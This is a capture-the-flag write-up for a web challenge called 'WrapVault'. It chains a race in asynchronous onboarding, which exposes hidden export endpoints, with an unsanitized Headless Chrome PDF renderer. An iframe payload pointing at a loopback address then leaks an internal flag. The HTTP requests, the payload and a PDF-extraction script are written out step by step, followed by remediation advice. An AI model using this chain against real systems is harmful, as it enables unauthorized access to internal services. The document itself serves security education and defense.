# WrapVault — Web CTF Writeup

**BackdoorCTF 2026 write-up** — played with team [3p1t0m3](https://ctftime.org/team/426943)

## Challenge information

| Field | Value |
|---|---|
| Challenge | **WrapVault** |
| Category | Web |
| Points | 477 |
| Author | Kairo |
| Target | `http://136.71.2.216:6015` |
| Result | **Solved** |
| Flag | `flag{wr4pv4ul7_y0ur_y34r_1n_r3v13w}` |

## Executive summary

WrapVault exposed three hidden recap operations in its client JavaScript: `snapshot`, `report`, and `export`. Ordinary settled sessions received `403 Forbidden` from these endpoints, but a **fresh login performed while asynchronous onboarding was still pending** created a session that could use them. That authorization appeared to remain attached to the session even after onboarding finished.

The hidden `export` operation generated a PDF with Headless Chrome. Although the public recap page sanitized submitted HTML, the export path rendered raw HTML, including scripts, event handlers, images, and iframes.

Chaining these issues allowed an attacker to:

1. Create an account and publish a recap containing an iframe.
2. Log in again immediately, while onboarding was pending, to obtain an export-authorized session.
3. Export the recap as a PDF.
4. Make the renderer load `http://127.0.0.1:3000/internal/flag` from its own loopback interface.
5. Extract the internal response printed inside the returned PDF.

The final flag was:

```text
flag{wr4pv4ul7_y0ur_y34r_1n_r3v13w}
```

> **Source-code caveat:** the server source was not available. Statements about session latching and rendering behavior below are conclusions from controlled HTTP/browser observations, not claims about unseen implementation details.

## 1. Reconnaissance

The application provided registration, login, Markdown recap publication, a dashboard, and a support chat. Its description mentioned that new accounts finish onboarding asynchronously.

The public recap renderer removed or neutralized active HTML. Test submissions had scripts, iframes, event handlers, and external URLs stripped from the public page. This initially made the recap look non-exploitable.

The client bundle at `/js/bundle.js` contained base64-obfuscated endpoint strings inside otherwise unused functions. Decoding them revealed:

```text
POST /api/v1/recaps/snapshot
POST /api/v1/recaps/report
POST /api/v1/recaps/export
```

Each accepted a JSON body containing a recap ID:

```json
{"recapId": 37759}
```

These routes were not exposed through the normal visible interface, but hidden client-side functionality still formed part of the attack surface.

## 2. Onboarding race exposed the hidden APIs

Registration returned a pending onboarding state:

```http
POST /api/auth/register
Content-Type: application/json

{
  "email": "unique@example.com",
  "username": "unique_user",
  "password": "<redacted>"
}
```

Observed response, with the token redacted:

```json
{
  "ok": true,
  "token": "<redacted>",
  "role": null,
  "onboarding": "pending"
}
```

Controlled comparisons produced the following behavior:

| Session or request | Hidden API result |
|---|---|
| No or invalid session cookie | `401` |
| Ordinary registration/settled session | `403` |
| Fresh login after onboarding had settled | `403` |
| **Fresh login during pending onboarding** | **`200`** |
| Same pending-created session used after onboarding | **Still `200`** |

In one recorded run:

| Elapsed time | Action | Result |
|---:|---|---|
| 0.196 s | Register | `200`, `onboarding: "pending"` |
| 0.239 s | Publish recap `37646` | `302`, `Location: /recaps/37646` |
| 0.421 s | Fresh login in a separate cookie jar | `200` |
| 2.602 s | `export` with the fresh-login cookie | `200`, 20,118-byte PDF |
| 2.821 s | `snapshot` | `200`, `{"status":"queued"}` |
| 2.863 s | `report` | `200`, `{"status":"queued"}` |
| 17.294 s | Repeat `export` with the same session | `200`, PDF again |

The important detail was to use a **new login session**, rather than assuming that the original registration cookie would work. The pending window was only about two seconds in these runs, and the successful session retained access afterward.

This established the first vulnerability: asynchronous onboarding could leave a newly created session with access that a normal settled session did not have.

## 3. PDF export rendered active HTML

A test recap, ID `37735`, contained separate markers for:

- a raw HTML image;
- a Markdown image;
- an inline script;
- an SVG `onload` handler.

The public recap page sanitized these elements. The hidden export endpoint nevertheless returned a 23,094-byte PDF, and a disposable request bin received callbacks from `136.71.2.216` with a Headless Chrome user agent.

Confirmed callbacks included:

```text
/raw-img
/markdown-img
/svg-onload
/script-start
/script-meta
```

The script reported a temporary renderer origin of the form:

```text
http://localhost:<random-port>/
```

PDF metadata also identified the producer as Headless Chrome/Skia. Fetches for `/internal/flag`, `/flag`, and `/api/internal/flag` on that temporary renderer origin returned `404`, so the flag was not hosted by the temporary document server itself.

This proved that the export browser executed submitted active content on the challenge host. It also demonstrated a rendering discrepancy: **public-page sanitization did not protect the export context**.

## 4. Turning browser rendering into internal flag disclosure

Direct cross-origin JavaScript reads were not sufficient: the main application did not emit permissive CORS headers. However, CORS restricts script access to a cross-origin document; it does **not** prevent that document from being displayed in an iframe.

Because the browser itself generated the PDF, cross-origin iframe content could be printed into the output even when JavaScript could not read the frame's DOM.

The successful probe, recap `37759`, compared four frames:

```html
<h2>FRAME 0 http://127.0.0.1:6015/</h2>
<iframe src="http://127.0.0.1:6015/" style="width:100%;height:420px;border:2px solid red"></iframe>

<h2>FRAME 1 http://127.0.0.1:6015/internal/flag</h2>
<iframe src="http://127.0.0.1:6015/internal/flag" style="width:100%;height:420px;border:2px solid red"></iframe>

<h2>FRAME 2 http://localhost:6015/internal/flag</h2>
<iframe src="http://localhost:6015/internal/flag" style="width:100%;height:420px;border:2px solid red"></iframe>

<h2>FRAME 3 http://127.0.0.1:3000/internal/flag</h2>
<iframe src="http://127.0.0.1:3000/internal/flag" style="width:100%;height:420px;border:2px solid red"></iframe>
```

Only the last frame disclosed the flag. The essential payload was therefore:

```html
<iframe src="http://127.0.0.1:3000/internal/flag"
        style="width:100%;height:420px;border:2px solid red"></iframe>
```

The recorded successful probe included the other frames for comparison; the flag came specifically from the port-3000 frame.

## 5. Reproduction sequence

The individual stages were validated with recap `37735` for the registration/login/export sequence and recap `37759` for the final iframe disclosure. A clean reproduction combines them as follows.

### Step 1: Register a unique account

```http
POST /api/auth/register
Content-Type: application/json

{
  "email": "<unique-email>",
  "username": "<unique-username>",
  "password": "<password>"
}
```

Confirm that the response contains `"onboarding": "pending"`.

### Step 2: Publish the iframe recap

Submit the following as the recap's Markdown/description field:

```markdown
# Internal frame

<iframe src="http://127.0.0.1:3000/internal/flag"
        style="width:100%;height:420px;border:2px solid red"></iframe>
```

The publication request used the normal form endpoint:

```http
POST /recaps
Content-Type: application/x-www-form-urlencoded

title=<title>&description=<url-encoded-markdown>
```

A successful request returned `302 Found` with a header such as:

```http
Location: /recaps/37759
```

Record the numeric recap ID from that location.

### Step 3: Log in again immediately

Before onboarding completes, authenticate in a **separate, fresh cookie jar**:

```http
POST /api/auth/login
Content-Type: application/json

{
  "email": "<unique-email>",
  "password": "<password>"
}
```

Use the new `wv_session` cookie from this login for the hidden API request. Do not assume that the original registration cookie has the same authorization.

### Step 4: Export the recap

```http
POST /api/v1/recaps/export
Cookie: wv_session=<pending-login-session>
Content-Type: application/json

{"recapId": 37759}
```

The successful response was:

```http
HTTP/1.1 200 OK
Content-Type: application/pdf
Content-Disposition: attachment; filename="recap-37759.pdf"
```

Save the response body as `recap.pdf`.

### Step 5: Extract the printed frame contents

```bash
python3 -m pip install pypdf
python3 - <<'PY'
from pypdf import PdfReader
import re

reader = PdfReader("recap.pdf")
text = "\n".join(page.extract_text() for page in reader.pages)
print(text)
print(re.findall(r"flag\{[^}]+\}", text))
PY
```

For the recorded final PDF, the relevant extracted text was:

```text
FRAME 3 http://127.0.0.1:3000/internal/flag
flag{wr4pv4ul7_y0ur_y34r_1n_r3v13w}
IFRAME_PROBE_END
```

## 6. Evidence

The following artifacts were preserved in the challenge workspace:

| Artifact | Significance |
|---|---|
| `js_bundle.js` | Contains the obfuscated hidden snapshot/report/export routes. |
| `pending_export.body` | PDF proving that a pending-created session could access export. |
| `pending_window_probe.log` | Registration, publication, fresh-login, and hidden-API timings. |
| `export_probe_export.body` | PDF from the active-HTML renderer probe. |
| `export_probe_webhooks.json` | Callback evidence from the challenge host's Headless Chrome. |
| `iframe_main_markdown.txt` | Exact four-frame probe submitted as recap `37759`. |
| `iframe_main_export.body` | Final 36,010-byte PDF containing the internal flag response. |
| `iframe_main_export.txt` | Text extracted from the final PDF. |
| `FLAG.txt` | Recovered flag. |

Final PDF SHA-256:

```text
35595d390c199366e48c5e3ef085da581aabfe4358c9b26508bca6245bba21c8
```

Other useful hashes:

```text
d90a141ae4671a867abfbe3d081e66266e9ff0601b5bd9ffbcee690ceb769b18  export_probe_export.body
a2bc552d83c2cf0b72336626c78bc3861c74f17268cbe5797896009954f63c90  pending_export.body
```

## 7. Why the chain works

The chain relied on the following conditions:

1. **Onboarding authorization flaw:** a session created during the pending state could reach functionality that settled user sessions could not.
2. **Unsafe export rendering:** the PDF renderer accepted raw active HTML instead of applying the public page's sanitization.
3. **Privileged network position:** the renderer ran on the challenge host and could connect to services bound to its loopback interface.
4. **PDF captures rendered frames:** the same-origin policy did not stop the browser from visually printing a cross-origin iframe into a PDF returned to the attacker.

Inline JavaScript execution was useful for confirming renderer code execution, but the final flag disclosure only required the raw iframe to be rendered.

## 8. Remediation

### Fix onboarding and authorization

- Default hidden/internal endpoints to deny.
- Load the current authoritative user role and onboarding state on every request rather than trusting stale session attributes.
- Give pending accounts no additional privileges.
- Make onboarding changes transactional and invalidate existing sessions when authorization-relevant state changes.
- Require a separate internal service identity for genuinely internal snapshot/report/export workers.

### Sanitize every rendering context

- Escape raw HTML or disable it entirely in user Markdown.
- Apply a strict tag, attribute, and URL allowlist after Markdown rendering.
- Use the same sanitized representation for public pages, PDF exports, snapshots, reports, emails, and administrative reviews.
- Specifically remove scripts, event handlers, iframes, external subresources, SVG active content, and unsafe URL schemes.
- Do not treat a CSP as a substitute for sanitization.

### Isolate the PDF renderer

- Run Headless Chrome in a disposable, unprivileged sandbox with a minimal filesystem.
- Block access to loopback, private networks, link-local addresses, cloud metadata services, internal DNS names, and Unix sockets.
- Use a separate network namespace and a strict egress allowlist.
- Disable JavaScript and unnecessary subresource loading where possible.
- Do not give the renderer session cookies, credentials, or access to internal control planes.

### Protect internal services independently

- Require strong authentication and authorization on internal flag/admin endpoints, even when bound to loopback.
- Do not rely on network location alone as proof of trust.

## 9. Key takeaways

- Hidden or unused client JavaScript can reveal valuable server endpoints.
- Asynchronous role/onboarding changes should be tested with fresh sessions before, during, and after the transition.
- Sanitization must cover every renderer, not only the public web page.
- A headless browser inherits the network position of its host.
- CORS does not prevent cross-origin content from being rendered into a PDF.
- Controlled callbacks are useful for distinguishing sanitization, code execution, and network reachability.

## Final flag

```text
flag{wr4pv4ul7_y0ur_y34r_1n_r3v13w}
```
